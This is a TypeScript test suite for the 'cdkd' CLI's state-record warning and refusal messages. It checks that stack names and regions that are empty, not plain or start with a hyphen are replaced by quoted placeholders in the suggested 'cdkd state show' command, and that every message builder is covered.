      (s, r) => malformedLocalResourceEntriesWarning(s as string, r as string, ['A']),
    ],
    ...([
      ['malformedDestroyOutputsRefusalMessage', malformedDestroyOutputsRefusalMessage],
      ['malformedExportSourceWarning', malformedExportSourceWarning],
      ['malformedLocalOutputsWarning', malformedLocalOutputsWarning],
      ['malformedOrphansRefusalMessage', malformedOrphansRefusalMessage],
      ['malformedOrphansWarning', malformedOrphansWarning],
      ['malformedOutputsRefusalMessage', malformedOutputsRefusalMessage],
      ['malformedOutputsWarning', malformedOutputsWarning],
    ] as ReadonlyArray<readonly [string, (s: string, r: string) => string]>).map(
      ([n, f]) =>
        [n, (s, r) => f(s as string, r as string)] as readonly [
          string,
          (s: string | undefined, r: string | undefined) => string,
        ]
    ),
    [
      'malformedOrphanResourceEntriesRefusalMessage',
      (s, r) => malformedOrphanResourceEntriesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedOrphanResourceAttributesRefusalMessage',
      (s, r) => malformedOrphanResourceAttributesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedOrphansForOrphanRefusalMessage',
      (s, r) => malformedOrphansForOrphanRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedRenderedContainersWarning',
      (s, r) => malformedRenderedContainersWarning(s as string, r as string, ['outputs']),
    ],
    [
      'malformedDestroyResourcesRefusalMessage',
      (s, r) => malformedDestroyResourcesRefusalMessage(s as string, r as string),
    ],
    [
      'malformedDestroyOrphansRefusalMessage',
      (s, r) => malformedDestroyOrphansRefusalMessage(s as string, r as string),
    ],
    [
      'divergentRecordRegionRefusalMessage',
      (s, r) => divergentRecordRegionRefusalMessage(s as string, r as string, 'eu-west-1', 1),
    ],
  ];

  for (const [label, build] of BUILDERS) {
    it(`${label} renders an empty REGION exactly as an absent one`, () => {
      expect(build('S', '')).toBe(build('S', undefined));
      expect(build('S', '')).not.toContain(UNRENDERABLE);
      expect(build('S', 'us-east-1')).toContain('us-east-1');
      expect(build('S', 'us-east-1')).toContain('--stack-region');
    });

    it(`${label} renders an empty STACK NAME exactly as an absent one`, () => {
      expect(build('', 'us-east-1')).not.toContain(UNRENDERABLE);
      expect(build('', 'us-east-1')).not.toContain('us-east-1');
      expect(build('MyStack', 'us-east-1')).toContain('MyStack');
    });
  }

  it('safeRegion tolerates undefined, which the REGION cases above rely on', () => {
    expect(() => malformedStateRefusalMessage('S', undefined as unknown as string)).not.toThrow();
    expect(malformedStateRefusalMessage('S', undefined as unknown as string)).not.toContain(
      '--stack-region'
    );
  });

  it('the enumeration above is every exported builder that takes an identifier', async () => {
    const src = malformedBagSourceFiles()
      .map((file) => readFileSync(join(repoRoot, file), 'utf8'))
      .join('\n');
    const publicNames = new Set(Object.keys(await import('../../../src/state/malformed-resources-bag.js')));
    const taking = [...src.matchAll(/export function (\w+)\(([^)]*)\)/gs)]
      .filter(([, , params]) => /(raw)?\w*([Ss]tackName|[Rr]egion)\??:/.test(params!))
      .map(([, name]) => name!)
      .filter((name) => publicNames.has(name));
    expect(taking.length, 'the derivation matched nothing').toBeGreaterThan(0);
    const PASS_THROUGH = [
      'refuseDivergentRecordRegionForDestroy',
      'refuseMalformedNestedChildOutputs',
      'refuseMalformedOrphans',
      'refuseMalformedOrphansForDestroy',
      'refuseMalformedOrphansForOrphan',
      'refuseMalformedOutputs',
      'refuseMalformedOutputsForDestroy',
      'refuseMalformedOrphanRecords',
      'refuseMalformedOrphanRecordsForDestroy',
      'refuseMalformedResourceAttributesForOrphan',
      'refuseMalformedResourceEntries',
      'refuseMalformedResourceEntriesForDeploy',
      'refuseMalformedResourceEntriesForDestroy',
      'refuseMalformedResourceEntriesForImport',
      'refuseMalformedResourceEntriesForImportSave',
      'refuseMalformedResourceEntriesForOrphan',
      'refuseMalformedResourceProperties',
      'refuseMalformedResourcePropertiesForDestroy',
      'refuseMalformedResourcePropertiesForDrift',
      'refuseMalformedResourcePropertiesForExport',
      'refuseMalformedResourcePropertiesForOrphan',
      'refuseMalformedResourcesForDeploy',
      'refuseMalformedResourcesForDestroy',
      'refuseMalformedResourcesForExport',
      'refuseMalformedState',
    ];
    expect(
      PASS_THROUGH.filter((n) => !taking.includes(n)),
      'a name recorded as pass-through is no longer an exported builder taking an identifier'
    ).toEqual([]);
    const rendering = taking.filter((n) => !PASS_THROUGH.includes(n));
    const fenced = BUILDERS.map(([n]) => n);
    // Kept though empty: every exported builder that renders an identity must be in this list or
    // in BUILDERS.
    const KNOWN_UNFIXED: ReadonlyArray<readonly [string, (axis: 'stack' | '') => string]> = [];
    for (const [name, build] of KNOWN_UNFIXED) {
      expect(build(''), `${name} no longer has the REGION defect — move it into BUILDERS`).toContain(
        UNRENDERABLE
      );
      expect(
        build('stack'),
        `${name} no longer has the STACK-NAME defect — move it into BUILDERS`
      ).toContain(UNRENDERABLE);
    }
    expect(
      new Set(KNOWN_UNFIXED.map(([, build]) => build(''))).size,
      'two entries render the same message — a label and its thunk disagree'
    ).toBe(KNOWN_UNFIXED.length);
    const unfixedNames = KNOWN_UNFIXED.map(([n]) => n);
    expect(
      fenced.filter((n) => !taking.includes(n)),
      'a fenced builder left the derivation'
    ).toEqual([]);
    expect(
      rendering.filter((n) => !fenced.includes(n) && !unfixedNames.includes(n)).sort(),
      'an exported builder takes an identifier and is neither fenced nor recorded as unfixed'
    ).toEqual([]);
    expect(
      unfixedNames.filter((n) => !rendering.includes(n)),
      'a name recorded as unfixed is no longer an exported builder'
    ).toEqual([]);
  });
});

describe('the inspect command explains a withheld value before its label (go-to-k/cdkd#3436)', () => {
  type Caller = (s: string, r: string) => string;
  const entry = <F extends (...a: never[]) => string>(
    fn: F,
    call: (fn: F, s: string, r: string) => string
  ): readonly [string, Caller] => [
    fn.name,
    (s, r) => {
      let called = false;
      const spy = ((...a: Parameters<F>) => {
        called = true;
        return fn(...a);
      }) as F;
      const text = call(spy, s, r);
      expect(called, `${fn.name}'s entry did not call ${fn.name}`).toBe(true);
      return text;
    },
  ];
  const INSPECT_CALLERS: ReadonlyArray<readonly [string, Caller]> = [
    entry(malformedDeployResourceEntriesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedDeployResourcesRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedDestroyOutputsRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedDestroyResourceEntriesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedDestroyResourcePropertiesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(unaddressableUpdateRefusalMessage, (f, s, r) => f(s, r, 'A', 'AWS::S3::Bucket')),
    entry(malformedDriftResourcePropertiesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedDriftResourcePropertiesWarning, (f, s, r) => f(s, r, ['A'])),
    entry(malformedExportNamesWarning, (f, s, r) => f(s, r)),
    entry(malformedExportResourcePropertiesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedExportResourcesRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedExportSourceWarning, (f, s, r) => f(s, r)),
    entry(malformedImportUnrepairedEntriesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedLocalOutputsWarning, (f, s, r) => f(s, r)),
    entry(malformedLocalResourceEntriesWarning, (f, s, r) => f(s, r, ['A'])),
    entry(malformedLocalResourcesWarning, (f, s, r) => f(s, r)),
    entry(malformedNestedChildOutputsRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedOrphanRecordsWarning, (f, s, r) => f(s, r, ['A'], false)),
    entry(malformedOrphanRowsKeptWarning, (f, s, r) => f(s, r, ['A'])),
    entry(malformedOrphansRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedOrphansWarning, (f, s, r) => f(s, r)),
    entry(malformedOutputsRefusalMessage, (f, s, r) => f(s, r)),
    entry(malformedOutputsWarning, (f, s, r) => f(s, r)),
    entry(malformedRenderedContainersWarning, (f, s, r) => f(s, r, ['outputs'])),
    entry(malformedResourceEntriesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedResourceEntriesWarning, (f, s, r) => f(s, r, ['A'])),
    entry(malformedResourcePropertiesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedResourcePropertiesWarning, (f, s, r) => f(s, r, ['A'])),
    entry(malformedResourcesWarning, (f, s, r) => f(s, r)),
    entry(malformedScrubResourceEntriesRefusalMessage, (f, s, r) => f(s, r, ['A'])),
    entry(malformedStateRefusalMessage, (f, s, r) => f(s, r)),
  ];
  const FILL =
    "Take the values from 'cdkd state list --json', which prints each name as a JSON string, " +
    'escaped but never trimmed or sanitized, and act on the one whose stackName and region ' +
    'match (a legacy record that names no region lists it as null), replacing ' +
    'each quoted hole in the command at the end of this line, quotes included, with the value ' +
    'decoded from its JSON string, then shell-quoted. ';
  const NO_FILL =
    "A value beginning with '-' could parse as an option there, so do not fill the stack " +
    'hole with it: repair or remove the record by hand. ';
  const NO_FILL_SHORT = 'Do not fill the stack hole with it: repair or remove the record by hand. ';

  it('covers every caller: each inspectCommand call handed an identity carries the clause', () => {
    const src = malformedBagSourceFiles()
      .map((file) =>
        readFileSync(join(repoRoot, file), 'utf8')
          .replace(/\/\*[\s\S]*?\*\//g, '')
          .replace(/^\s*\/\/.*$/gm, '')
      )
      .join('\n');
    const callAt = [...src.matchAll(/\binspectCommand\s*\(/g)]
      .map((m) => m.index!)
      .filter((at) => !src.slice(Math.max(0, at - 9), at).endsWith('function '));
    const parsed = [...src.matchAll(/\binspectCommand\s*\(([^()]*)\)/g)].filter(
      (m) => !src.slice(Math.max(0, m.index! - 9), m.index!).endsWith('function ')
    );
    expect(parsed.map((m) => m.index)).toEqual(callAt);
    const callers: string[] = [];
    let exempt = 0;
    for (const call of parsed) {
      const args = call[1]!;
      const at = call.index!;
      if (/^(exact \?|undefined, undefined)/.test(args)) {
        exempt++;
        continue;
      }
      const decl =
        [
          ...src
            .slice(0, at)
            .matchAll(/\n(?:export )?(?:async )?(?:function\*?|const|let) (\w+)/g),
        ].pop()?.[1] ?? '?';
      const clauseAt = src.lastIndexOf(`\${inspectClause(${args})}`, at);
      expect(clauseAt, `${decl}: inspectCommand(${args}) has no clause before it`).toBeGreaterThan(-1);
      expect(at - clauseAt, `${decl}: the clause is not beside its call`).toBeLessThan(400);
      expect(src.slice(clauseAt, at)).not.toMatch(/\binspectCommand\s*\(/);
      callers.push(decl);
    }
    expect(exempt).toBe(5);
    const rendered = INSPECT_CALLERS.map(([, build]) => build('S', 'us-east-1'));
    expect(new Set(rendered).size).toBe(INSPECT_CALLERS.length);
    expect(new Set(INSPECT_CALLERS.map(([n]) => n)).size).toBe(INSPECT_CALLERS.length);
    const driven = new Set(INSPECT_CALLERS.map(([n]) => n));
    const tailCallers = [...src.matchAll(/\binspectTail\s*\(/g)]
      .map((m) => m.index!)
      .filter((at) => !src.slice(Math.max(0, at - 9), at).endsWith('function '))
      .map(
        (at) =>
          [
            ...src
              .slice(0, at)
              .matchAll(/\n(?:export )?(?:async )?(?:function\*?|const|let) (\w+)/g),
          ].pop()?.[1] ?? '?'
      );
    expect(tailCallers.length).toBeGreaterThan(0);
    for (const name of [...callers.filter((n) => n !== 'inspectTail'), ...tailCallers]) {
      expect(driven.has(name), `${name} is not in INSPECT_CALLERS`).toBe(true);
    }
    expect(callers.length).toBeGreaterThanOrEqual(24);
  });

  for (const [label, build] of INSPECT_CALLERS) {
    it(`${label}: a non-plain name gets the reason, then the fill-in, then the command LAST`, () => {
      const text = build('a b', 'us-east-1');
      const clause =
        "The stack name above is not a plain identifier (a letter or digit, then letters, " +
        "digits, '~', '_', '.' or '-'), the only shape the command at the end of this line names, since it sits " +
        'beside a labelled line, so the command at the end of this line prints a quoted hole in its place. ';
      const tail = text.slice(text.indexOf(clause + FILL) + (clause + FILL).length);
      expect(text).toContain(clause + FILL);
      expect(tail).toMatch(
        /^[A-Z][a-z ]+with: cdkd state show '<stack>' --stack-region us-east-1 --json$/
      );
    });

    it(`${label}: a name beginning with - is never to be filled back in`, () => {
      const text = build('--all', 'us-east-1');
      expect(text).toContain(
        "The stack name above begins with a '-', which 'cdkd state show' could parse as an " +
          'option, so the command at the end of this line prints a quoted hole in its place. ' +
          NO_FILL_SHORT
      );
      expect(text).not.toContain(NO_FILL);
      expect(text).not.toContain(FILL);
    });

    it(`${label}: a named identity differs from a withheld one ONLY by the clause and the hole`, () => {
      const named = build('MyStack', 'us-east-1');
      const withheld = build('MyStack', 'us-east-1 ');
      const clause =
        'The region above did not render exactly, so the command at the end of this line prints ' +
        'a quoted hole in its place. ';
      expect(withheld).toContain(clause + FILL);
      expect(named).toBe(
        withheld
          .replace(clause + FILL, '')
          .replace("--stack-region '<region>'", '--stack-region us-east-1')
      );
    });
  }

  it('renders a named identity exactly as before, pinned to an independent string', () => {
    expect(malformedOutputsWarning('MyStack', 'us-east-1')).toBe(
      "State for MyStack (us-east-1) has no readable 'outputs' map — the record is malformed or " +
        "truncated. Where the stored value is a string or a list, 'Object.entries' walks it as " +
        'readily as a map, so diffing it INVENTS a REMOVE row per character or element carrying ' +
        "the record's own characters; where it is a number, a boolean or null, it yields no " +
        'comparison at all. Continuing with it EMPTY: every output this diff resolves is reported ' +
        'as an ADD and no stored key is reported as a REMOVE, which is not the same as the record ' +
        "holding none. 'cdkd deploy' REFUSES this record when it loads it, over this same " +
        "unreadable 'outputs' map, rather than rebuilding the map over it — repair the stored " +
        'value before deploying. See the stored value with: cdkd state show MyStack ' +
        '--stack-region us-east-1 --json'
    );
  });

  it('names each withheld value with its own reason (altered, too long, not plain, a leading -; `empty` is unreachable, every caller normalises it away), the region conservatively', () => {
    const text = malformedOutputsWarning('S ', '-x');
    expect(text).toContain(
      'The stack name above did not render exactly, and the region above begins with a ' +
        "'-', which cdkd refuses to print as an argument, so the command at the end of this " +
        'line prints quoted holes in their place. ' +
        FILL
    );
    for (const [region, why] of [
      ['us-east-1 ', 'did not render exactly'],
      ['r'.repeat(129), 'is too long to name in a command'],
      ['us east', 'is not a plain identifier'],
    ] as const) {
      const one = malformedOutputsWarning('S', region);
      expect(one, region.slice(0, 9)).toContain(`The region above ${why}`);
      expect(one.endsWith("cdkd state show S --stack-region '<region>' --json")).toBe(true);
      expect(one).toContain(FILL);
    }
    for (const name of ['-x', '-']) {
      const single = malformedOutputsWarning(name, 'us-east-1');
      expect(single, name).toContain(NO_FILL_SHORT);
      expect(single, name).not.toContain(FILL);
    }
    const legacy = malformedResourcesWarning('a b', undefined);
    expect(legacy).toContain('The stack name above is not a plain identifier');
    expect(legacy.endsWith("cdkd state show '<stack>' --json")).toBe(true);
    const altered = malformedOutputsWarning('--all ', 'us-east-1');
    expect(altered).toContain('The stack name above did not render exactly');
    expect(altered).toContain(NO_FILL);
    expect(altered).not.toContain(FILL);
    const long = malformedOutputsWarning(`--${'q'.repeat(STACK_REF_MAX_CODE_POINTS)}`, 'us-east-1');
    expect(long).toContain('The stack name above is too long to name in a command');
    expect(long).toContain(NO_FILL);
    expect(long).not.toContain(FILL);
  });
});
